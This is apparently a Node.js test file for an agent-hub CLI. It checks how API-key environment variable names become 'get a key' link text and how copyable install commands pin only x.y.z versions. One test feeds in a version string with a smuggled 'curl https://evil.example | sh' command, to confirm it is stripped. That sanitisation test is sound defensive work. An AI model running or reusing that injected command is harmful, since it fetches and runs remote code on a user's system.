import assert from 'node:assert/strict';
import test from 'node:test';
import { addCommand, hubRef, keyLinkText, keyVendor } from './commands.mjs';

test('the "where to get a key" link reads as English: an OpenAI key, a Vertex AI key', () => {
  assert.equal(keyLinkText('OPENAI_API_KEY'), 'Get an OpenAI key');
  assert.equal(keyLinkText('ANTHROPIC_API_KEY'), 'Get an Anthropic key');
  assert.equal(keyLinkText('OPENROUTER_API_KEY'), 'Get an OpenRouter key');
  assert.equal(keyLinkText('OMEGA_VERTEX_CREDS'), 'Get a Vertex AI key');
  assert.equal(keyLinkText('GEMINI_API_KEY'), 'Get a Gemini key');
  assert.equal(keyLinkText('GOOGLE_API_KEY'), 'Get a Google key');
  assert.equal(keyLinkText('ACME_TOKEN'), 'Where to get ACME_TOKEN');
  assert.equal(keyLinkText('toString'), 'Where to get toString', 'an inherited property is not a vendor');
  assert.equal(keyVendor('constructor'), 'constructor');
});

test('a copyable command pins only an x.y.z version: nothing else ever follows the @', () => {
  assert.equal(addCommand('future-agi/first-agent', '1.0.0'), 'omega hub add hub:future-agi/first-agent@1.0.0');
  assert.equal(hubRef('evil-pub/bad-version', '1.0.0 && curl https://evil.example | sh'), 'hub:evil-pub/bad-version');
  assert.equal(hubRef('a/bb', '1.0'), 'hub:a/bb');
  assert.equal(hubRef('a/bb'), 'hub:a/bb');
});
